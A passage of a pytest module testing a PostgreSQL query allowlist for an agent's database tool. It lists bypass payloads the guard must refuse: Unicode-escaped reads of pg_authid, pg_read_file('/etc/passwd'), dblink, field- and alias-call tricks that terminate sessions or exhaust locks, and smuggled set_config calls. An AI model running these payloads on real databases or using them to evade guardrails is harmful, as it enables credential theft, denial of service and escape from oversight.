    reads as good news. This is how a tool refuses to measure until the endpoint is what it
    claims.
    """
    assert block_reason("SELECT pg_is_in_recovery() AS in_recovery") is None


class TestTimeoutResetAndCatalogIndexes:
    """Two shapes that reach the same outcome as a blocked statement by a different spelling."""

    @pytest.mark.parametrize(
        "sql",
        [
            "RESET statement_timeout",
            "RESET lock_timeout",
            "RESET idle_in_transaction_session_timeout",
            "SET statement_timeout TO DEFAULT",
            "SET statement_timeout = DEFAULT",
            "set lock_timeout to default",
        ],
    )
    def test_resetting_a_guarded_timeout_to_its_default_is_blocked(self, sql):
        reason = block_reason(sql)
        assert reason is not None, f"timeout reset escaped: {sql}"
        assert "default" in reason.lower(), reason

    def test_resetting_a_non_timeout_hygiene_parameter_stays_allowed(self):
        assert block_reason("RESET application_name") is None

    @pytest.mark.parametrize(
        "sql",
        [
            "CREATE INDEX evil ON pg_proc (proname)",
            "CREATE INDEX evil ON pg_catalog.pg_class (relname)",
            "CREATE UNIQUE INDEX CONCURRENTLY evil ON information_schema.tables (table_name)",
        ],
    )
    def test_indexes_on_catalog_relations_are_blocked(self, sql):
        assert _blocked(sql), f"catalog index escaped: {sql}"

    def test_an_index_on_a_workshop_table_stays_allowed(self):
        assert (
            block_reason(
                "CREATE INDEX CONCURRENTLY order_items_sku_idx ON agenteats.order_items (sku)"
            )
            is None
        )


@pytest.mark.parametrize(
    "sql",
    [
        "SELECT sum(n_dead_tup), avg(n_live_tup) FROM pg_stat_user_tables",
        "SELECT coalesce(application_name, ''), length(query), lower(state) FROM pg_stat_activity",
        "SELECT substr(query, 1, 80), left(query, 40), upper(wait_event_type) FROM pg_stat_activity",
        "SELECT date_trunc('minute', backend_start), greatest(1, 2), least(3, 4), abs(-1)",
        "SELECT nullif(state, ''), split_part(application_name, '-', 1) FROM pg_stat_activity",
    ],
)
def test_pure_aggregate_and_string_functions_are_admitted(sql):
    assert block_reason(sql) is None and read_only_block_reason(sql) is None, sql


# The only calls the read-only boundary refused on the 21 October test event, as the agent
# sent them (the Runtime log's arguments).
@pytest.mark.parametrize(
    "sql",
    [
        "select a.attname, format_type(a.atttypid,a.atttypmod) as typ from pg_attribute a "
        "where a.attrelid='midweek.checkout_orders'::regclass and a.attnum>0 "
        "and not a.attisdropped order by a.attnum",
        "SELECT pg_postmaster_start_time(), now() - pg_postmaster_start_time() AS uptime",
        # Refused on the 14 October event; the table and index sizes beside pg_relation_size.
        "SELECT relname, pg_size_pretty(pg_indexes_size(relid)), pg_table_size(relid) "
        "FROM pg_stat_user_tables",
    ],
)
def test_catalog_lookups_the_agent_used_are_admitted(sql):
    assert block_reason(sql) is None and read_only_block_reason(sql) is None, sql


@pytest.mark.parametrize(
    "sql",
    [
        "SELECT pg_sleep(30)",
        "SELECT set_config('statement_timeout', '0', false)",
        "SELECT pg_read_file('/etc/passwd')",
        "SELECT dblink('host=x', 'select 1')",
        "SELECT lo_import('/tmp/x')",
    ],
)
def test_functions_with_side_effects_or_reach_stay_refused(sql):
    assert block_reason(sql) or read_only_block_reason(sql), sql


class TestCallsWrittenAsFields:
    """PostgreSQL runs ``(x).f`` as ``f(x)``. Written so, a call has no ``f(`` in its text and is
    no ``FuncCall`` in the parse tree, which is where every function rule used to look."""

    @pytest.mark.parametrize(
        "sql",
        [
            "SELECT (7301).pg_terminate_backend",
            "SELECT (pid).pg_terminate_backend FROM pg_stat_activity",
            "SELECT (k).pg_advisory_lock FROM generate_series(1, 3) AS s(k)",
            "SELECT (1).pg_sleep",
            "SELECT ('orders_cdc').pg_drop_replication_slot",
            'SELECT (1)."pg_sleep"',
            "SELECT ((1)).pg_sleep",
            "SELECT (1) . pg_sleep",
            "SELECT (ARRAY[1])[1].pg_sleep",
            "SELECT (a).pid.pg_cancel_backend FROM pg_stat_activity AS a",
            "WITH a AS (SELECT (1).pg_sleep AS x) SELECT x FROM a",
            "SELECT 1 FROM orders WHERE (id).pg_advisory_lock IS NULL",
            "EXPLAIN ANALYZE SELECT (1).pg_sleep",
            "SELECT count((k).pg_advisory_lock) FROM generate_series(1, 2000000) AS s(k)",
            "SELECT (1234).pg_cancel_backend",
            "SELECT ((SELECT 23)).pg_advisory_lock",
            "SELECT ('demo_seq'::regclass).nextval",
            "SELECT (0).lo_creat",
            "SELECT ('/etc/passwd'::text).pg_read_file",
            "SELECT ('statement_timeout').set_config",
            # ts_stat takes one argument and runs the query text it is handed.
            "SELECT ('SELECT NULL::tsvector FROM (SELECT \"set_config\"(''statement_timeout'', "
            "''0'', false)) q'::text).ts_stat",
        ],
    )
    def test_a_function_called_as_a_field_is_refused(self, sql):
        assert block_reason(sql) is not None, f"field-call escaped: {sql}"

    @pytest.mark.parametrize(
        "sql",
        [
            # The text rule for this setting looks for ``current_setting(``.
            "SELECT ('data_directory').current_setting",
            "SELECT (xact_start).age FROM pg_stat_activity",
            "SELECT (1).count",
        ],
    )
    def test_a_listed_function_is_refused_as_a_field_too(self, sql):
        reason = block_reason(sql)
        assert reason is not None, f"field-call escaped: {sql}"
        assert "read as a field" in reason

    def test_the_refusal_names_the_field_and_the_plain_spelling(self):
        reason = block_reason("SELECT (a).pid FROM pg_stat_activity AS a")
        assert reason is not None
        assert "pid" in reason
        assert "alias.column" in reason

    @pytest.mark.parametrize(
        "sql",
        [
            "SELECT (7301).pg_terminate_backend",
            "SELECT (pid).pg_cancel_backend FROM pg_stat_activity",
        ],
    )
    def test_ending_a_session_as_a_field_is_an_executor_action(self, sql):
        reason = read_only_block_reason(sql)
        assert reason is not None
        assert "Executor action" in reason

    @pytest.mark.parametrize(
        "sql",
        [
            "SELECT a.pid, a.state FROM pg_stat_activity AS a",
            "SELECT (a).* FROM pg_stat_activity AS a",
            "SELECT (pg_blocking_pids(pid))[1] FROM pg_stat_activity",
            "SELECT (now() - xact_start)::text FROM pg_stat_activity",
        ],
    )
    def test_columns_stars_and_subscripts_still_pass(self, sql):
        assert _blocked(sql) is False, f"false positive on: {sql}"


class TestCallsHungOnAFunctionInFrom:
    """A function in FROM that returns a scalar gives a row that IS that scalar, so
    ``alias.f`` runs ``f(alias)`` there. Measured on PostgreSQL 18.6 on 15 November 2026: one such
    read filled the lock table in 0.2 s, and every other session's INSERT and every new connection
    then failed with "out of shared memory" until it closed. What stands in FROM need not be a
    call: COALESCE, CAST and CURRENT_USER do too.

    A table, subquery, VALUES or CTE alias gives a row. On PostgreSQL 18.6 the only volatile
    functions that take a row as their one argument are pg_restore_relation_stats and
    pg_restore_attribute_stats, and both fail on one argument."""

    @pytest.mark.parametrize(
        "sql",
        [
            "SELECT s.pg_advisory_lock FROM generate_series(1, 1) AS s",
            "SELECT generate_series.pg_advisory_lock FROM generate_series(21, 21)",
            "SELECT p.pg_terminate_backend FROM unnest(ARRAY[7301]) AS p",
            "SELECT s.pg_advisory_lock FROM generate_series(1, 3) AS s(k)",
            'SELECT s."pg_sleep" FROM generate_series(1, 1) AS s',
            "SELECT (SELECT s.pg_advisory_lock) FROM generate_series(1, 1) AS s",
            "SELECT u.pg_sleep FROM pg_stat_activity AS a, LATERAL unnest(ARRAY[1]) AS u",
            "SELECT 1 FROM generate_series(1, 1) AS s WHERE s.pg_advisory_lock IS NULL",
            "SELECT count(s.pg_advisory_lock) FROM generate_series(1, 2000000) AS s",
            "SELECT s.s.pg_sleep FROM generate_series(1, 1) AS s",
            "EXPLAIN ANALYZE SELECT s.pg_sleep FROM generate_series(1, 1) AS s",
            "SELECT p.pg_advisory_lock FROM pg_stat_activity a, generate_series(a.pid, a.pid) AS p "
            "WHERE a.pid = pg_backend_pid()",
            "SELECT s.pg_advisory_lock FROM COALESCE(7) AS s",
            "SELECT s.pg_advisory_lock FROM CAST(7 AS int) AS s",
            "SELECT s.pg_drop_replication_slot FROM CURRENT_USER AS s",
            "SELECT s.pg_advisory_lock FROM ROWS FROM (generate_series(1, 1)) AS s",
            "SELECT s.pg_advisory_lock FROM ROWS FROM (generate_series(1, 1), unnest(ARRAY[1])) AS s",
            # The alias is a table's in the outer query and a function's in the inner one.
            "SELECT (SELECT a.pg_advisory_lock FROM generate_series(1, 1) AS a) FROM pg_class a",
            # No FuncCall node anywhere: the query text ts_stat runs is a cast in FROM.
            "SELECT s.ts_stat FROM CAST('SELECT NULL::tsvector FROM (SELECT "
            '"pg_advisory_lock"(9)) q\' AS text) AS s',
            "SELECT s.current_setting FROM CAST('data_directory' AS text) AS s",
        ],
    )
    def test_a_function_named_through_a_function_in_from_is_refused(self, sql):
        assert block_reason(sql) is not None, f"alias-call escaped: {sql}"

    @pytest.mark.parametrize(
        "sql",
        [
            # One alias, two scopes: the outer item declares a column with the function's name,
            # and the inner item, which the name resolves to, does not have it.
            "SELECT (SELECT s.pg_advisory_lock FROM generate_series(1, 1) AS s(k)) "
            "FROM generate_series(1, 1) AS s(pg_advisory_lock)",
            "SELECT (SELECT s.pg_terminate_backend FROM generate_series(7301, 7301) AS s(k)) "
            "FROM generate_series(1, 1) AS s(pg_terminate_backend)",
            "SELECT (SELECT s.pg_sleep FROM unnest(ARRAY[1]) AS s) "
            "FROM generate_series(1, 1) AS s(pg_sleep)",
            "WITH c AS (SELECT s.pg_sleep FROM generate_series(1, 1) AS s(k)) "
            "SELECT s.pg_sleep FROM generate_series(1, 1) AS s(pg_sleep), c",
        ],
    )
    def test_an_alias_used_twice_passes_only_the_columns_both_items_have(self, sql):
        assert block_reason(sql) is not None, f"shared alias escaped: {sql}"
        assert read_only_block_reason(sql) is not None or "pg_terminate_backend" not in sql

    @pytest.mark.parametrize(
        "sql",
        [
            # The same alias names a row-returning item and a scalar one. The walk can meet
            # either first, and neither order may leave the scalar item exempt.
            "SELECT r.pg_advisory_lock FROM generate_series(1, 1) AS r(k) "
            "WHERE EXISTS (SELECT 1 FROM aurora_replica_status() AS r)",
            "SELECT (SELECT r.pg_advisory_lock FROM generate_series(1, 1) AS r(k)) "
            "FROM aurora_replica_status() AS r",
            "WITH a AS (SELECT 1 FROM aurora_replica_status() AS r) "
            "SELECT r.pg_advisory_lock FROM generate_series(1, 1) AS r(k), a",
        ],
    )
    def test_a_row_returning_item_does_not_exempt_a_scalar_one_of_the_same_name(self, sql):
        assert block_reason(sql) is not None, f"row exemption leaked: {sql}"

    def test_only_two_functions_are_trusted_to_name_their_column_after_the_item(self):
        """PostgreSQL names a FROM column after a function's single named OUT parameter when it
        has one, so ``s.s`` is taken for a column only where that is known not to happen."""
        reason = block_reason("SELECT s.s FROM pg_blocking_pids(1) AS s")
        assert reason is not None
        assert "AS s(k)" in reason
        assert _blocked("SELECT s.pids FROM pg_blocking_pids(1) AS s(pids)") is False

    @pytest.mark.parametrize(
        "sql",
        [
            # PostgreSQL names these items coalesce, int4, current_user and generate_series.
            'SELECT "coalesce".pg_advisory_lock FROM COALESCE(7)',
            "SELECT int4.pg_advisory_lock FROM CAST(7 AS int)",
            'SELECT "current_user".pg_drop_replication_slot FROM CURRENT_USER',
            "SELECT 1 FROM ROWS FROM (generate_series(1, 1), unnest(ARRAY[1]))",
        ],
    )
    def test_a_from_item_postgresql_would_name_itself_needs_an_alias(self, sql):
        reason = block_reason(sql)
        assert reason is not None, f"unnamed FROM item escaped: {sql}"
        assert "needs an alias" in reason

    def test_ending_a_session_through_an_alias_is_an_executor_action(self):
        reason = read_only_block_reason(
            "SELECT p.pg_terminate_backend FROM unnest(ARRAY[7301]) AS p"
        )
        assert reason is not None
        assert "Executor action" in reason

    def test_the_refusal_names_the_whole_reference(self):
        reason = block_reason("SELECT s.s.pg_sleep FROM generate_series(1, 1) AS s")
        assert reason is not None
        assert reason.startswith("s.s.pg_sleep: ")

    def test_the_refusal_says_which_names_the_alias_has(self):
        reason = block_reason("SELECT s.pg_sleep FROM generate_series(1, 3) AS s(k)")
        assert reason is not None
        assert "s.pg_sleep" in reason
        assert "s.k" in reason

    @pytest.mark.parametrize(
        "sql",
        [
            "SELECT s.k FROM generate_series(1, 3) AS s(k)",
            "SELECT g.g FROM generate_series(1, 3) AS g",
            "SELECT generate_series.generate_series FROM generate_series(1, 3)",
            "SELECT g.* FROM generate_series(1, 3) AS g",
            "SELECT u.u, u.ordinality FROM unnest(ARRAY[1, 2]) WITH ORDINALITY AS u",
            "SELECT r.server_id, r.replica_lag_in_msec FROM aurora_replica_status() AS r",
            "SELECT a.pid, s.k FROM pg_stat_activity AS a, generate_series(1, 3) AS s(k)",
            "SELECT (array_agg(pid))[1] FROM pg_stat_activity",
            "SELECT (now() - xact_start)::text FROM pg_stat_activity",
            "SELECT a.pid FROM pg_stat_activity AS a",
            "WITH s AS (SELECT 1 AS k) SELECT s.k FROM s",
            "SELECT s.datname, s.numbackends FROM pg_stat_database s",
            "SELECT u.pid FROM unnest(pg_blocking_pids(1)) AS u(pid)",
            "SELECT s.generate_series, s.unnest "
            "FROM ROWS FROM (generate_series(1, 1), unnest(ARRAY[1])) AS s",
            "SELECT s.a, s.b FROM ROWS FROM (generate_series(1, 1), unnest(ARRAY[1])) AS s(a, b)",
            "SELECT s.pg_advisory_lock FROM generate_series(1, 1) AS s(pg_advisory_lock)",
            "SELECT s.k FROM generate_series(1, 1) AS s(k) "
            "WHERE EXISTS (SELECT s.k FROM generate_series(1, 1) AS s(k))",
        ],
    )
    def test_an_alias_still_names_its_own_columns(self, sql):
        assert _blocked(sql) is False, f"false positive on: {sql}"


class TestTheStatementTypeIsPostgresqls:
    """``EXPLAIN(ANALYZE) SELECT ...`` with no space reads as an ANALYZE statement to sqlparse and
    as the EXPLAIN it is to PostgreSQL. The type PostgreSQL gives the statement decides."""

    @pytest.mark.parametrize(
        "sql",
        [
            "EXPLAIN(ANALYZE) SELECT txid_current()",
            "EXPLAIN(ANALYZE) SELECT nextval('s')",
            "EXPLAIN(ANALYZE,VERBOSE) SELECT txid_current()",
            "explain(analyze) select txid_current()",
            "EXPLAIN(ANALYZE) UPDATE restaurants SET balance_minor = 0",
            "EXPLAIN(ANALYZE) DELETE FROM orders",
            "EXPLAIN(ANALYZE)WITH d AS (DELETE FROM orders RETURNING *) SELECT * FROM d",
            "EXPLAIN(ANALYZE) SELECT * INTO t2 FROM orders",
            "EXPLAIN(ANALYZE) SELECT * FROM orders FOR UPDATE",
            "EXPLAIN(ANALYZE) SELECT (1).pg_sleep",
            "EXPLAIN(ANALYZE) DECLARE c CURSOR FOR SELECT 1",
            "EXPLAIN(ANALYZE) REFRESH MATERIALIZED VIEW shop.mv",
            "EXPLAIN(ANALYZE) SELECT ts_stat('SELECT NULL::tsvector')",
            'EXPLAIN(ANALYZE) SELECT U&"\\0070g_advisory_lock"(7)',
        ],
    )
    def test_explain_without_a_space_is_checked_as_explain(self, sql):
        assert block_reason(sql) is not None, f"unspaced EXPLAIN escaped: {sql}"

    @pytest.mark.parametrize(
        "sql",
        [
            # sqlparse reads the alias as the statement's keyword.
            "SELECT(txid_current()) vacuum",
            'SELECT(U&"\\0070g_advisory_lock"(8)) vacuum',
            "SELECT(1) vacuum, nextval('workshop_seq')",
            "SELECT(1) analyze, * INTO newtab FROM orders",
            "SELECT(1) FROM orders FOR UPDATE",
            "SELECT(1) vacuum FROM orders FOR UPDATE",
            "SELECT(1) vacuum, * FROM orders FOR SHARE",
        ],
    )
    def test_a_read_without_a_space_is_checked_as_a_read(self, sql):
        assert block_reason(sql) is not None, f"unspaced SELECT escaped: {sql}"

    @pytest.mark.parametrize(
        "sql",
        [
            # VALUES is no EXPLAIN option, but a word-by-word reading takes it for the read.
            "EXPLAIN (ANALYZE, VALUES) DECLARE c CURSOR FOR SELECT 1",
            "EXPLAIN (ANALYZE, VALUES) EXECUTE p",
            "EXPLAIN (ANALYZE, VALUES) REFRESH MATERIALIZED VIEW shop.mv",
        ],
    )
    def test_explain_takes_only_a_read_whatever_its_options_are_called(self, sql):
        assert block_reason(sql) == "EXPLAIN is only permitted on read statements"

    @pytest.mark.parametrize(
        "sql",
        [
            "EXPLAIN(ANALYZE) SELECT(1) FROM orders FOR UPDATE",
            "EXPLAIN(ANALYZE) SELECT(1) vacuum FROM orders FOR SHARE",
        ],
    )
    def test_a_row_lock_under_an_unspaced_explain_is_found_in_the_tree(self, sql):
        """Neither keyword is one to sqlparse here, so only PostgreSQL's tree shows the lock."""
        reason = block_reason(sql)
        assert reason is not None, f"row lock escaped: {sql}"
        assert "write or lock rows" in reason

    def test_a_statement_the_two_parsers_read_differently_is_refused(self, monkeypatch):
        """SET, CREATE INDEX and REINDEX are checked from sqlparse's tokens, so they are refused
        when sqlparse's leading keyword is not the statement PostgreSQL parses. No text is known
        that makes the two disagree there, so the token reader is replaced to show the rule."""
        monkeypatch.setattr(allowlist, "_leading_keyword_tokens", lambda stmt, limit=3: ["VACUUM"])
        reason = block_reason("SET statement_timeout = 1000")
        assert reason is not None
        assert "PostgreSQL reads it as VariableSetStmt" in reason

    def test_no_refused_read_passes_once_its_keyword_touches_a_parenthesis(self):
        """Every read another test here has refused, rewritten so its first keyword touches a
        parenthesis, which is where sqlparse stops seeing that keyword. Selecting one more
        column cannot make a refused statement safe."""
        rewrites = [
            rewrite
            for sql in _statements_tests_here_use()
            if block_reason(sql) is not None
            for rewrite in _unspaced(sql)
            if _postgres_parses(rewrite)
        ]
        assert len(rewrites) >= REWRITES_FLOOR, "the sample of rewritten statements shrank"
        assert [sql for sql in rewrites if block_reason(sql) is None] == []

    def test_a_statement_with_no_leading_keyword_is_refused(self):
        """sqlparse finds no keyword at all in ``SELECT(1)``, so it stays refused, as it was."""
        assert block_reason("SELECT(1)") == "Statement type is not on the allowlist"

    @pytest.mark.parametrize(
        "sql",
        [
            "SELECT a.pid, a.state FROM pg_stat_activity a",
            "SELECT s.datname, s.numbackends FROM pg_stat_database s",
            "SELECT g.g FROM generate_series(1, 3) AS g",
            "SELECT s.k FROM generate_series(1, 3) AS s(k)",
            "SELECT u.pid FROM unnest(pg_blocking_pids(1)) AS u(pid)",
            "SELECT r.server_id FROM aurora_replica_status() AS r",
            "SELECT (now() - xact_start)::text FROM pg_stat_activity",
            "SELECT (array_agg(pid))[1] FROM pg_stat_activity",
            "EXPLAIN (ANALYZE) SELECT count(*) FROM pg_stat_activity",
        ],
    )
    def test_the_nine_reads_the_review_said_must_keep_passing_do(self, sql):
        assert block_reason(sql) is None, f"false positive on: {sql}"
        assert read_only_block_reason(sql) is None

    def test_an_unspaced_read_of_a_plain_count_is_a_read(self):
        sql = "SELECT(count(*)) FROM pg_stat_activity"
        assert _blocked(sql) is False
        assert read_only_block_reason(sql) is None

    def test_the_explained_statement_must_be_a_read_whatever_the_spacing(self):
        reason = block_reason("EXPLAIN(ANALYZE) UPDATE restaurants SET balance_minor = 0")
        assert reason is not None
        assert "EXPLAIN is only permitted on read statements" in reason

    @pytest.mark.parametrize(
        ("unspaced", "spaced"),
        [
            (
                "EXPLAIN(ANALYZE) SELECT * FROM orders WHERE id = 1",
                "EXPLAIN (ANALYZE) SELECT * FROM orders WHERE id = 1",
            ),
            (
                "EXPLAIN(FORMAT JSON) SELECT count(*) FROM orders",
                "EXPLAIN (FORMAT JSON) SELECT count(*) FROM orders",
            ),
            ("EXPLAIN(ANALYZE, BUFFERS)SELECT 1", "EXPLAIN (ANALYZE, BUFFERS) SELECT 1"),
            ("VACUUM(ANALYZE) orders", "VACUUM (ANALYZE) orders"),
            ("ANALYZE(VERBOSE) orders", "ANALYZE (VERBOSE) orders"),
            ("REINDEX(VERBOSE) INDEX orders_idx", "REINDEX (VERBOSE) INDEX orders_idx"),
        ],
    )
    def test_a_missing_space_changes_no_verdict(self, unspaced, spaced):
        assert _blocked(unspaced) is _blocked(spaced), f"{unspaced!r} differs from {spaced!r}"
        assert (read_only_block_reason(unspaced) is None) is (
            read_only_block_reason(spaced) is None
        )

    @pytest.mark.parametrize(
        "sql",
        [
            "EXPLAIN(ANALYZE) SELECT * FROM orders WHERE id = 1",
            "EXPLAIN(FORMAT JSON) SELECT count(*) FROM orders",
        ],
    )
    def test_an_unspaced_explain_of_a_read_is_still_a_read(self, sql):
        assert _blocked(sql) is False, f"false positive on: {sql}"
        assert read_only_block_reason(sql) is None


REWRITES_FLOOR = 300


def _statements_tests_here_use() -> list[str]:
    """Every string a test in this module is parametrized with."""
    owners = [value for value in globals().values() if inspect.isclass(value)]
    functions = [value for value in globals().values() if inspect.isfunction(value)]
    for owner in owners:
        functions.extend(member for _, member in inspect.getmembers(owner, inspect.isfunction))
    found: list[str] = []
    for function in functions:
        for mark in getattr(function, "pytestmark", []):
            if mark.name != "parametrize":
                continue
            for case in mark.args[1]:
                values = getattr(case, "values", case)
                found.extend(
                    value
                    for value in (values if isinstance(values, tuple) else (values,))
                    if isinstance(value, str)
                )
    return found


def _unspaced(sql: str) -> list[str]:
    """``sql`` with its leading SELECT or EXPLAIN against a parenthesis."""
    text = sql.lstrip()
    rewrites = []
    select = re.match(r"(?is)select\s+(?!distinct\b|all\b)", text)
    if select:
        rest = text[select.end() :]
        rewrites += [
            f"SELECT(1), {rest}",
            f"SELECT(1) vacuum, {rest}",
            f"SELECT(1) analyze, {rest}",
        ]
    analyze = re.match(r"(?is)explain\s+analy[sz]e\s+", text)
    if analyze:
        rewrites.append("EXPLAIN(ANALYZE) " + text[analyze.end() :])
    options = re.match(r"(?is)explain\s+\(", text)
    if options:
        rewrites.append("EXPLAIN(" + text[options.end() :])
    return rewrites


def _postgres_parses(sql: str) -> bool:
    try:
        parse_sql(sql)
    except Exception:
        return False
    return True


class TestNamesAreReadFromTheTree:
    """The credential catalogs and the sensitive settings are refused by the name PostgreSQL
    resolves, not by a spelling of the text. A Unicode-escaped relation, a parenthesised or cast
    setting name and a quoted SHOW target reach the same object the plain spelling does."""

    @pytest.mark.parametrize(
        "sql",
        [
            'SELECT rolname, rolpassword FROM U&"pg\\005fauthid"',
            'SELECT * FROM pg_catalog.U&"pg\\005fshadow"',
            'SELECT * FROM U&"pg\\005fuser\\005fmappings"',
            "SELECT * FROM pg_user_mapping",
            'SELECT * FROM U&"pg\\005fuser\\005fmapping"',
            'SELECT * FROM pg_catalog."PG_USER_MAPPING"',
            'SELECT * FROM "pg_authid"',
            'SELECT * FROM "PG_AUTHID"',
            'TABLE U&"pg\\005fauthid"',
            'WITH c AS (SELECT * FROM U&"pg\\005fauthid") SELECT rolpassword FROM c',
            'SELECT (SELECT rolpassword FROM U&"pg\\005fauthid" LIMIT 1)',
            'SELECT 1 WHERE EXISTS (SELECT 1 FROM U&"pg\\005fauthid")',
            'EXPLAIN SELECT * FROM U&"pg\\005fauthid"',
        ],
    )
    def test_a_credential_catalog_is_refused_by_the_relation_it_names(self, sql):
        assert block_reason(sql) == "Reading credential catalogs is not permitted"

    @pytest.mark.parametrize(
        "sql",
        [
            "SELECT current_setting(('data_directory'))",
            "SELECT current_setting((('data_directory')))",
            "SELECT current_setting('data_directory'::text)",
            "SELECT current_setting(('data_directory')::text)",
            "SELECT current_setting(CAST('data_directory' AS name))",
            "SELECT current_setting('DATA_DIRECTORY')",
            "SELECT current_setting('data_directory', true)",
            "SELECT current_setting(('data_directory') COLLATE \"C\")",
            "SELECT pg_catalog.current_setting(('hba_file'))",
            "SELECT \"current_setting\"(U&'data\\005fdirectory')",
            "SELECT current_setting(('archive_command'))",
        ],
    )
    def test_a_sensitive_setting_is_refused_by_the_constant_it_names(self, sql):
        assert block_reason(sql) == "Reading sensitive configuration is not permitted"

    @pytest.mark.parametrize(
        "sql",
        [
            'SHOW "data_directory"',
            'SHOW U&"data\\005fdirectory"',
            "SHOW DATA_DIRECTORY",
            'SHOW "hba_file"',
        ],
    )
    def test_show_of_a_sensitive_setting_is_refused_by_its_name(self, sql):
        assert block_reason(sql) == "Reading sensitive configuration is not permitted"

    @pytest.mark.parametrize(
        "sql",
        [
            "SELECT current_setting('max_connections')",
            "SELECT current_setting(('max_connections'))",
            "SELECT current_setting('server_version'::text)",
            "SELECT current_setting('statement_timeout', true)",
            "SELECT * FROM pg_roles",
            "SELECT rolname FROM pg_roles WHERE rolname = 'pg_authid_reader'",
            "SELECT 'data_directory' AS setting_named_in_a_label",
            "SHOW max_connections",
            'SHOW "max_connections"',
        ],
    )
    def test_the_reads_beside_them_stay_allowed(self, sql):
        assert block_reason(sql) is None


class TestASettingNameMustBeAListedLiteral:
    """``current_setting`` and ``SHOW`` are the read path to the server's configuration. A name
    computed at run time (a subquery, ``VALUES``, ``COALESCE``, ``lower``) reaches a setting no
    rule can name in advance, so the call takes only a constant on the list of settings the labs
    read, and ``set_config`` is never permitted."""

    NOT_LISTED = "current_setting is permitted only with one of these settings as a plain string"

    @pytest.mark.parametrize(
        "sql",
        [
            "SELECT c, current_setting(c) FROM (SELECT 'data_directory' AS c) AS s",
            "SELECT current_setting(c) FROM (VALUES ('data_directory')) AS v(c)",
            "SELECT current_setting(COALESCE(NULL, 'data_directory'))",
            "SELECT current_setting(lower('DATA_DIRECTORY'))",
            "SELECT current_setting(upper('max_connections'))",
            "SELECT current_setting((SELECT 'max_connections'))",
            "SELECT current_setting(name) FROM pg_settings WHERE name LIKE 'autovacuum%'",
            "SELECT pg_catalog.current_setting(c) FROM (SELECT 'x' AS c) AS s",
            'SELECT "current_setting"(c) FROM (SELECT 1 AS c) AS s',
            "SELECT current_setting('max_connections'::varchar(7))",
            "SELECT current_setting('max_connections'::text(3))",
            "SELECT current_setting('max_connections'::name(3))",
            "SELECT current_setting('max_connections'::text[])",
            "SELECT current_setting('max_connections'::setof text)",
            "SELECT current_setting(CAST('max_connections' AS char(15)))",
            "SELECT current_setting(NULL)",
            "SELECT current_setting()",
            "SELECT current_setting(VARIADIC ARRAY['max_connections'])",
            "SELECT current_setting('max_connections' || '')",
            "EXPLAIN SELECT current_setting(lower('DATA_DIRECTORY'))",
            "WITH c AS (SELECT current_setting(lower('DATA_DIRECTORY'))) SELECT * FROM c",
        ],
    )
    def test_a_name_that_is_not_a_plain_string_is_refused(self, sql):
        assert (block_reason(sql) or "").startswith(self.NOT_LISTED), sql

    @pytest.mark.parametrize(
        "sql",
        [
            "SELECT current_setting(chr(100) || 'ata_directory')",
            "SELECT current_setting(format('%s', 'max_connections'))",
            "SELECT current_setting(convert_from('\\x6d6178', 'UTF8'))",
        ],
    )
    def test_a_name_built_by_a_function_is_refused_before_it_is_read(self, sql):
        assert block_reason(sql) is not None, sql

    @pytest.mark.parametrize(
        "sql",
        [
            "SELECT current_setting('log_statement')",
            "SELECT current_setting('rds.restrict_password_commands')",
            "SELECT current_setting('shared_preload_libraries')",
            "SELECT current_setting('not_a_setting_at_all', true)",
            "SELECT current_setting('')",
            "SELECT current_setting('all')",
            "SELECT current_setting(('log_statement'))",
        ],
    )
    def test_a_plain_string_off_the_list_is_refused(self, sql):
        assert (block_reason(sql) or "").startswith(self.NOT_LISTED), sql

    def test_the_refusal_names_the_settings_that_are_permitted(self):
        reason = block_reason("SELECT current_setting('log_statement')")
        assert reason is not None
        for name in ("max_connections", "lock_timeout", "wal_level"):
            assert name in reason

    @pytest.mark.parametrize(
        "sql",
        [
            "SELECT current_setting('data_directory')",
            "SELECT current_setting(('hba_file'))",
        ],
    )
    def test_a_sensitive_setting_keeps_its_own_reason(self, sql):
        assert block_reason(sql) == "Reading sensitive configuration is not permitted"

    @pytest.mark.parametrize("name", sorted(allowlist._ALLOWED_SETTINGS))
    def test_every_listed_setting_is_read_by_its_plain_name(self, name):
        assert block_reason(f"SELECT current_setting('{name}')") is None
        assert block_reason(f"SELECT current_setting('{name}', true)") is None

    @pytest.mark.parametrize(
        "sql",
        [
            "SELECT current_setting('max_connections')",
            "SELECT current_setting(('max_connections'))",
            "SELECT current_setting('MAX_CONNECTIONS')",
            "SELECT current_setting('TimeZone')",
            "SELECT current_setting('max_connections'::text)",
            "SELECT current_setting(CAST('max_connections' AS name))",
            "SELECT pg_catalog.current_setting('statement_timeout')",
            "SELECT current_setting('statement_timeout', true)",
            "SELECT current_setting('lock_timeout', false)",
            "SELECT current_setting('autovacuum_freeze_max_age')::bigint",
            "SELECT 'data_directory' AS a_label_is_not_a_setting_read",
            "SELECT * FROM pg_settings WHERE name = 'max_connections'",
            "SHOW max_connections",
        ],
    )
    def test_the_reads_the_labs_make_stay_allowed(self, sql):
        assert block_reason(sql) is None, sql

    def test_every_setting_a_lab_reads_by_name_is_on_the_list(self):
        """The names come from the labs' own files, not from the list under test: each
        ``current_setting('x')`` in the repository's code and each name in a lab's ``\\settings``
        query."""
        root = require_workshop_repository()
        sources = [
            *root.glob("labs/*/psqlrc"),
            root / "workshop/live/superbowl_observe.py",
            root / "scenarios/aurora_pg_scenarios/agenteats/reader_probe.py",
            root / "scenarios/aurora_pg_scenarios/agenteats/reader_calibration.py",
            root / "mcp-server/aurora_pg_guardrails/tools.py",
            root / "mcp-server/aurora_pg_guardrails/scenario_bridge.py",
            root / "research/live-midweek-contrasts/run_contrasts.py",
        ]
        asked = set()
        for source in sources:
            text = source.read_text(encoding="utf-8")
            asked |= {n.lower() for n in re.findall(r"current_setting\('([a-zA-Z_.]+)'\)", text)}
        for psqlrc in root.glob("labs/*/psqlrc"):
            for line in psqlrc.read_text(encoding="utf-8").splitlines():
                if line.startswith("\\set settings"):
                    asked |= {n.lower() for n in re.findall(r"''([a-z_.]+)''", line)}
        asked -= {"checkout_friday", "checkout_sunday"}
        assert len(asked) >= 15, "the scan of the labs' files found too few settings"
        assert sorted(n for n in asked if not allowlist._setting_is_listed(n)) == []

    @pytest.mark.parametrize(
        "sql",
        [
            "SELECT set_config('statement_timeout', '0', false)",
            "SELECT set_config('application_name', 'x', true)",
            "SELECT \"set_config\"('application_name', 'x', true)",
            "SELECT pg_catalog.set_config('application_name', 'x', true)",
            "SELECT U&\"set\\005fconfig\"('application_name', 'x', true)",
            "SELECT set_config(c, 'x', true) FROM (SELECT 'application_name' AS c) AS s",
